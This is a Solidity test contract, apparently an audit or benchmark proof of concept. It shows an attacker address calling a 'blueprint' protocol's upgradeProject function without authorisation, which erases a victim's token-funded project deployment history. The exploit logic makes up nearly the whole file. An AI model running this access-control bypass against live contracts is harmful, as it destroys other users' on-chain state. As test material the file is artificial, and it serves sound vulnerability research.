// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _configurePayment();

        bytes32 pid = keccak256("token-funded-project");
        _createTokenProject(victim, pid);

        (,, bytes32[] memory depsBefore) = blueprint.getProjectInfo(pid);
        assertEq(depsBefore.length, 1, "deployment request not stored");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (,, bytes32[] memory depsAfter) = blueprint.getProjectInfo(pid);
        assertEq(depsAfter.length, 0, "project deployment history not reset");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createTokenProject(address victim, bytes32 pid) private {
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }
}
